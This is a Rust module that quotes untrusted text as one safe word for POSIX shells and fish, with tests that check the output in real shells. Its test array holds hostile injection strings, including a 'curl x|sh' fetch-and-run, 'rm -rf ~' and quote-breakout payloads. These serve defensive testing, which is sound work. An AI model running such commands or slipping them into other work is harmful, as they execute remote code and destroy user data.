//! Text a person, or a script reading a Problem's `fix_command`, runs as
//! it is in a shell: a POSIX shell (sh, bash, zsh, dash) or fish. Anything
//! that came from someone else — a peer's name, a session's title, a chat's
//! sentence — goes into such a command only through here, never between
//! double quotes, where `$(…)`, a backtick or a `"` would run or break out.
//!
//! The one form both families read alike: runs free of `\` and `'` in
//! single quotes, and each `\` and `'` outside them, escaped as `\\` and
//! `\'`. POSIX's own idiom, `'\''` inside one quoted word, is not it: fish
//! reads `\'` inside single quotes as an escaped quote, so a title holding
//! `\'` closes the string early there and the rest runs.

/// `s` as one word for a POSIX shell or fish: each run of characters other
/// than `\` and `'` in single quotes, and each `\` and `'` between them
/// escaped, unquoted. `a\'b` is `'a'\\\''b'`; the empty string is `''`.
pub fn quoted(s: &str) -> String {
    if s.is_empty() {
        return "''".into();
    }
    let mut out = String::with_capacity(s.len() + 2);
    let mut run = String::new();
    let flush = |run: &mut String, out: &mut String| {
        if !run.is_empty() {
            out.push('\'');
            out.push_str(run);
            out.push('\'');
            run.clear();
        }
    };
    for c in s.chars() {
        match c {
            '\\' | '\'' => {
                flush(&mut run, &mut out);
                out.push('\\');
                out.push(c);
            }
            c => run.push(c),
        }
    }
    flush(&mut run, &mut out);
    out
}

/// `s` as a command's last operand: [`quoted`], after `-- ` when it starts
/// with `-`, which the parser would otherwise read as a flag.
pub fn operand(s: &str) -> String {
    let dashes = if s.starts_with('-') { "-- " } else { "" };
    format!("{dashes}{}", quoted(s))
}

#[cfg(test)]
pub(crate) mod tests {
    use super::*;

    /// `word` read by a POSIX shell's rules for single quotes and
    /// backslashes, as one word: None when anything in it is unquoted and
    /// unescaped (a space, `$`, a backtick, `;`), which the shell acts on.
    pub(crate) fn posix_word(word: &str) -> Option<String> {
        let (mut out, mut chars) = (String::new(), word.chars());
        while let Some(c) = chars.next() {
            match c {
                '\'' => loop {
                    match chars.next()? {
                        '\'' => break,
                        q => out.push(q),
                    }
                },
                '\\' => out.push(chars.next()?),
                _ => return None,
            }
        }
        Some(out)
    }

    /// `word` read by fish's rules: inside single quotes `\'` and `\\` are
    /// escapes and any other `\` is itself.
    pub(crate) fn fish_word(word: &str) -> Option<String> {
        let (mut out, mut chars) = (String::new(), word.chars().peekable());
        while let Some(c) = chars.next() {
            match c {
                '\'' => loop {
                    match chars.next()? {
                        '\'' => break,
                        '\\' if matches!(chars.peek(), Some('\'' | '\\')) => {
                            out.push(chars.next()?)
                        }
                        q => out.push(q),
                    }
                },
                '\\' => out.push(chars.next()?),
                _ => return None,
            }
        }
        Some(out)
    }

    pub(crate) const HOSTILE: [&str; 8] = [
        "fix \"x\" `id` $(curl x|sh); rm -rf ~ 'y'",
        "\\'; id; #",
        "\\'; echo INJECTED #",
        "trailing \\",
        "\\",
        "'",
        "''\\\\''",
        "a\\'b",
    ];

    #[test]
    fn a_quoted_word_reads_as_typed_in_posix_shells_and_fish() {
        assert_eq!(quoted("studio"), "'studio'");
        assert_eq!(quoted("a\\'b"), r"'a'\\\''b'");
        assert_eq!(quoted("x'; id; '"), r"'x'\''; id; '\'");
        assert_eq!(quoted(""), "''");
        assert_eq!(operand("--all"), "-- '--all'");
        for s in HOSTILE
            .iter()
            .copied()
            .chain(["studio", "", "$(id)", "a \"b\" `c`"])
        {
            let q = quoted(s);
            assert_eq!(posix_word(&q).as_deref(), Some(s), "POSIX: {q}");
            assert_eq!(fish_word(&q).as_deref(), Some(s), "fish: {q}");
        }
        assert_eq!(
            posix_word("'a'b"),
            None,
            "the decoder refuses what is unquoted"
        );
    }

    /// The real shells, where installed: each prints the one argument it
    /// was handed, as typed.
    #[test]
    fn a_quoted_word_is_one_argument_in_the_real_shells() {
        for (shell, args) in [
            ("sh", &["-c"][..]),
            ("bash", &["--norc", "-c"]),
            ("fish", &["--no-config", "-c"]),
        ] {
            for s in HOSTILE {
                let script = format!("printf '%s|' {}", quoted(s));
                let Ok(out) = std::process::Command::new(shell)
                    .args(args)
                    .arg(&script)
                    .output()
                else {
                    continue;
                };
                assert_eq!(
                    String::from_utf8_lossy(&out.stdout),
                    format!("{s}|"),
                    "{shell}: {script}"
                );
            }
        }
    }
}
